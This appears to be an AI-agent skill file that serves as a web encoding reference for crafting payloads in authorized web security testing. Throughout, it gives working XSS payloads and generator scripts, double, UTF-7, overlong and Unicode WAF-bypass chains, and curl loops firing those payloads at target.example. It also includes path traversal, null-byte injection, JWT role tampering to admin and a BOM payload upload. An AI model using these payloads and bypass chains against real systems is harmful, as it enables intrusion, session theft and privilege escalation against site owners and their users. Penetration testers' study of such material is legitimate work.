---
name: web-encoding-reference
description: >
  URL encoding, HTML entities, Base64, Unicode normalization, double encoding,
  UTF-7/UTF-8 tricks, charset-based bypass, encoding differential attacks for
  payload crafting. Use when crafting encoded payloads for web application
  security testing.
---

# Web Encoding Reference

## Purpose

Provide a comprehensive reference for web encoding schemes used in payload
crafting during security testing. Understanding encoding transformations is
essential for bypassing input filters, WAFs, and output encoding mechanisms.
This skill covers URL encoding, HTML entities, Base64, Unicode, and advanced
encoding differential techniques.

## Prerequisites

- Python 3.x for encoding scripts
- cURL for testing encoded payloads
- CyberChef (online or local) for visual encoding/decoding
- Burp Suite or Caido for request manipulation
- Understanding of the target application's input processing pipeline
- Written authorization for testing

## Core Workflow

### Phase 1 — URL Encoding (Percent Encoding)

URL encoding replaces unsafe characters with %HH hex values.

```bash
# Standard URL encoding reference
# Space = %20 (or + in form data)
# < = %3C  > = %3E  " = %22  ' = %27
# / = %2F  \ = %5C  ? = %3F  # = %23
# & = %26  = = %3D  ; = %3B  : = %3A
# @ = %40  ! = %21  $ = %24  ( = %28  ) = %29

# Encode a payload using Python
python3 -c "from urllib.parse import quote; print(quote('<script>alert(1)</script>'))"
# Output: %3Cscript%3Ealert%281%29%3C%2Fscript%3E

# Double URL encoding (bypass single decode filters)
python3 -c "from urllib.parse import quote; print(quote(quote('<script>alert(1)</script>')))"
# Output: %253Cscript%253Ealert%25281%2529%253C%252Fscript%253E

# Test single vs double encoding
curl -s "https://target.example/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
curl -s "https://target.example/search?q=%253Cscript%253Ealert(1)%253C/script%253E"

# Triple encoding (for deeply nested processing)
python3 -c "
from urllib.parse import quote
payload = '<script>alert(1)</script>'
single = quote(payload)
double = quote(single)
triple = quote(double)
print(f'Single: {single}')
print(f'Double: {double}')
print(f'Triple: {triple}')
"

# Mixed encoding (encode some chars, leave others)
# Useful when filters only check for specific encoded patterns
python3 -c "
payload = '<script>alert(1)</script>'
mixed = payload.replace('<', '%3C').replace('>', '%3E')
print(f'Mixed: {mixed}')
"

# URL encoding in path segments vs query parameters
# Path: %2F is / (may be decoded by server before routing)
# Query: %26 is & (separator), %3D is = (key=value)
curl -s "https://target.example/api/users%2F..%2Fadmin"
curl -s "https://target.example/api/users/..%252f..%252fadmin"
```

### Phase 2 — HTML Entity Encoding

HTML entities encode characters for safe display in HTML context.

```bash
# Named entities
# < = &lt;  > = &gt;  & = &amp;  " = &quot;  ' = &apos;
# / = &#47;  space = &nbsp;

# Decimal numeric entities
# < = &#60;  > = &#62;  " = &#34;  ' = &#39;

# Hexadecimal numeric entities
# < = &#x3C;  > = &#x3E;  " = &#x22;  ' = &#x27;

# Generate HTML entity encoded payloads
python3 -c "
payload = '<script>alert(1)</script>'
decimal = ''.join(f'&#{ord(c)};' for c in payload)
hexenc = ''.join(f'&#x{ord(c):x};' for c in payload)
print(f'Decimal: {decimal}')
print(f'Hex: {hexenc}')
"

# HTML entity bypass techniques
# Padding with zeros: &#0060; = &#60; = <
# Without semicolons (in some contexts): &#60 = <
# Mixed named and numeric: &lt;script&gt; or &#x3C;script&#x3E;

python3 -c "
# Generate zero-padded HTML entities
payload = '<img src=x onerror=alert(1)>'
padded = ''.join(f'&#000{ord(c)};' for c in payload)
print(f'Zero-padded: {padded}')

# Without semicolons
no_semi = ''.join(f'&#{ord(c)}' for c in payload)
print(f'No semicolons: {no_semi}')
"

# Test HTML entity XSS in attributes
curl -s "https://target.example/page?name=&#x3C;img%20src=x%20onerror=alert(1)&#x3E;"
```

### Phase 3 — Base64 and Other Binary Encodings

Encode/decode data for transport and bypass.

```bash
# Base64 encoding/decoding
echo -n '<script>alert(1)</script>' | base64
# PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

echo 'PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==' | base64 -d

# URL-safe Base64 (replace + with -, / with _, remove padding)
echo -n 'payload' | base64 | tr '+/' '-_' | tr -d '='

# Base64 in data URIs (XSS bypass)
echo -n '<script>alert(1)</script>' | base64
# Use in: data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

# Test Base64-encoded parameters
ENCODED=$(echo -n '{"user":"admin","role":"admin"}' | base64)
curl -s "https://target.example/api/action?data=$ENCODED"

# Hex encoding
echo -n '<script>' | xxd -p
# 3c7363726970743e

# Octal encoding
python3 -c "
payload = '<script>alert(1)</script>'
octal = ''.join(f'\\\\{ord(c):03o}' for c in payload)
print(f'Octal: {octal}')
"

# Base32 encoding
echo -n 'payload' | base32

# JWT token Base64 manipulation
python3 -c "
import base64, json
# Decode JWT payload
jwt_payload = 'eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4iLCJpYXQiOjE1MTYyMzkwMjJ9'
decoded = base64.urlsafe_b64decode(jwt_payload + '==')
data = json.loads(decoded)
print(json.dumps(data, indent=2))

# Modify and re-encode
data['role'] = 'admin'
encoded = base64.urlsafe_b64encode(json.dumps(data).encode()).decode().rstrip('=')
print(f'Modified: {encoded}')
"
```

### Phase 4 — Unicode and Character Set Tricks

Exploit Unicode normalization and character set differences.

```bash
# Unicode encoding formats
python3 -c "
char = '<'
print(f'UTF-8 hex: {char.encode(\"utf-8\").hex()}')        # 3c
print(f'UTF-16 hex: {char.encode(\"utf-16-be\").hex()}')    # 003c
print(f'UTF-32 hex: {char.encode(\"utf-32-be\").hex()}')    # 0000003c
print(f'Unicode escape: \\u003c')
print(f'HTML: &#x3c;')
"

# Unicode normalization attacks
# Some characters normalize to dangerous equivalents
python3 -c "
import unicodedata
# Fullwidth characters normalize to ASCII
chars = {
    'Fullwidth <': '\uff1c',  # ＜ normalizes to <
    'Fullwidth >': '\uff1e',  # ＞ normalizes to >
    'Fullwidth /': '\uff0f',  # ／ normalizes to /
    'Fullwidth quote': '\uff02',  # ＂ normalizes to \"
}
for name, char in chars.items():
    nfkc = unicodedata.normalize('NFKC', char)
    print(f'{name}: {char} ({hex(ord(char))}) -> NFKC: {nfkc} ({hex(ord(nfkc))})')
"

# JavaScript Unicode escapes
# \u003c = <   \u003e = >   \u0022 = "   \u0027 = '
# Test: <img src=x onerror=\u0061\u006c\u0065\u0072\u0074(1)>

# HTML Unicode escapes in event handlers
# <img src=x onerror="&#x61;&#x6c;&#x65;&#x72;&#x74;(1)">

# UTF-7 encoding (legacy bypass)
# +ADw-script+AD4-alert(1)+ADw-/script+AD4-
python3 -c "
payload = '<script>alert(1)</script>'
utf7 = payload.encode('utf-7').decode('ascii')
print(f'UTF-7: {utf7}')
"

# Overlong UTF-8 encoding (IDS/WAF bypass)
# < (0x3C) can be encoded as:
# Valid: 3C (1 byte)
# Overlong 2-byte: C0 BC
# Overlong 3-byte: E0 80 BC
python3 -c "
# Overlong UTF-8 representations (non-standard, used for bypass)
print('Valid UTF-8 <: \\x3c')
print('Overlong 2-byte: \\xc0\\xbc')
print('Overlong 3-byte: \\xe0\\x80\\xbc')
# Some older systems may decode these as <
"

# Homoglyph attacks (visually similar characters)
python3 -c "
homoglyphs = {
    'a': '\u0430',  # Cyrillic а
    'e': '\u0435',  # Cyrillic е
    'o': '\u043e',  # Cyrillic о
    'p': '\u0440',  # Cyrillic р
    'c': '\u0441',  # Cyrillic с
    'x': '\u0445',  # Cyrillic х
}
for ascii_char, homoglyph in homoglyphs.items():
    print(f'{ascii_char} -> {homoglyph} (U+{ord(homoglyph):04X})')
"
```

### Phase 5 — Encoding Chains and WAF Bypass

Combine multiple encoding layers to bypass security filters.

```bash
# Common WAF bypass encoding chains
python3 -c "
from urllib.parse import quote
import base64, html

payload = '<script>alert(1)</script>'

# Chain 1: HTML entity + URL encode
html_enc = html.escape(payload)
url_enc = quote(html_enc)
print(f'HTML+URL: {url_enc}')

# Chain 2: Base64 + URL encode
b64 = base64.b64encode(payload.encode()).decode()
url_b64 = quote(b64)
print(f'B64+URL: {url_b64}')

# Chain 3: Unicode escape + URL encode
uni = ''.join(f'\\\\u{ord(c):04x}' for c in payload)
url_uni = quote(uni)
print(f'Unicode+URL: {url_uni}')

# Chain 4: Double URL + HTML entities
double_url = quote(quote(payload))
print(f'Double URL: {double_url}')
"

# Test encoding bypass against WAF
PAYLOADS=(
  '<script>alert(1)</script>'
  '%3Cscript%3Ealert(1)%3C/script%3E'
  '%253Cscript%253Ealert(1)%253C/script%253E'
  '&#60;script&#62;alert(1)&#60;/script&#62;'
  '\u003cscript\u003ealert(1)\u003c/script\u003e'
  '<scr\x00ipt>alert(1)</scr\x00ipt>'
)

for p in "${PAYLOADS[@]}"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://target.example/search?q=$p")
  echo "$CODE: $p"
done

# Case-based bypass with encoding
curl -s "https://target.example/search?q=%3CScrIpT%3Ealert(1)%3C/ScRiPt%3E"

# Null byte injection with encoding
curl -s "https://target.example/search?q=%00%3Cscript%3Ealert(1)%3C/script%3E"
```

### Phase 6 — Context-Specific Encoding

Apply encoding appropriate to the injection context.

```bash
# HTML context — use HTML entities
# Input reflected in: <div>USER_INPUT</div>
# Payload: &lt;img src=x onerror=alert(1)&gt;

# HTML attribute context — use HTML entities and quote escapes
# Input reflected in: <input value="USER_INPUT">
# Payload: " onmouseover="alert(1)
# Encoded: &quot; onmouseover=&quot;alert(1)

# JavaScript string context — use JS escapes
# Input reflected in: var x = 'USER_INPUT';
# Payload: ';alert(1)//
# Encoded: \x27;alert(1)//  or \u0027;alert(1)//

# URL context — use URL encoding
# Input reflected in: <a href="USER_INPUT">
# Payload: javascript:alert(1)
# Encoded: javascript%3Aalert(1)

# CSS context — use CSS escapes
# Input reflected in: <div style="USER_INPUT">
# Payload: expression(alert(1))
# CSS escape: \65xpression(alert(1))

python3 -c "
# Generate context-aware encoded payloads
contexts = {
    'html_body': {'payload': '<img src=x onerror=alert(1)>',
                  'encode': lambda p: p.replace('<', '&lt;').replace('>', '&gt;')},
    'html_attr': {'payload': '\" onmouseover=\"alert(1)',
                  'encode': lambda p: p.replace('\"', '&quot;')},
    'js_string': {'payload': \"';alert(1)//\",
                  'encode': lambda p: p.replace(\"'\", '\\\\x27')},
    'url_param': {'payload': 'javascript:alert(1)',
                  'encode': lambda p: p.replace(':', '%3A')},
}
for ctx, info in contexts.items():
    print(f'{ctx}:')
    print(f'  Raw: {info[\"payload\"]}')
    print(f'  Encoded: {info[\"encode\"](info[\"payload\"])}')
    print()
"
```

### Phase 7 — Encoding Detection and Analysis

Identify encoding used by the target application.

```bash
# Detect response encoding
curl -sI https://target.example/ | grep -i "content-type"
# Look for: charset=utf-8, charset=iso-8859-1, etc.

# Test charset-based attacks
# If no charset declared, browser may auto-detect
# Force UTF-7 interpretation:
curl -s https://target.example/ | grep -i "charset"

# Check for encoding inconsistency between layers
# 1. Send encoded payload
# 2. Check how it appears in the response
# 3. Identify where decoding happens
curl -s "https://target.example/search?q=%3Ctest%3E" | grep -o "test\|%3C\|<"

# Identify encoding transformation pipeline
# Input -> URL decode -> WAF check -> URL decode -> Application
# If WAF checks after single decode but app double-decodes:
# %253C passes WAF check (sees %3C) but app sees <

# Test BOM (Byte Order Mark) injection
printf '\xef\xbb\xbf<script>alert(1)</script>' > bom-payload.txt
curl -s -X POST https://target.example/upload \
  -F "file=@bom-payload.txt" -H "Authorization: Bearer $TOKEN"
```

## Quick Reference

| Encoding Type     | Example: `<`              | Use Case                     |
|-------------------|---------------------------|------------------------------|
| URL Encoding      | %3C                       | URL parameters, path         |
| Double URL        | %253C                     | Double-decode bypass         |
| HTML Decimal      | &#60;                     | HTML body/attribute context  |
| HTML Hex          | &#x3C;                    | HTML body/attribute context  |
| HTML Named        | &lt;                      | HTML body context            |
| JS Unicode        | \u003c                    | JavaScript string context    |
| JS Hex            | \x3c                      | JavaScript string context    |
| CSS Escape        | \3c                       | CSS value context            |
| UTF-7             | +ADw-                     | Legacy charset bypass        |
| Base64            | PA==                      | Data URI, parameter encoding |
| Fullwidth Unicode | \uff1c                    | Unicode normalization bypass |

## Constraints

- Encoding bypass effectiveness depends on the specific filter implementation
- Double encoding only works if the server performs multiple decode passes
- UTF-7 attacks require the response charset to be unset or manipulable
- Overlong UTF-8 is rejected by modern parsers; only works on legacy systems
- HTML entity decoding only applies within HTML contexts, not JavaScript
- JavaScript Unicode escapes work differently inside and outside strings
- WAF bypass payloads should be tested incrementally, not all at once
- Some encodings are normalized by CDNs before reaching the application
- Always document which encoding technique bypassed which filter for the report
- Encoding-based bypasses indicate insufficient input validation, not just filter gaps
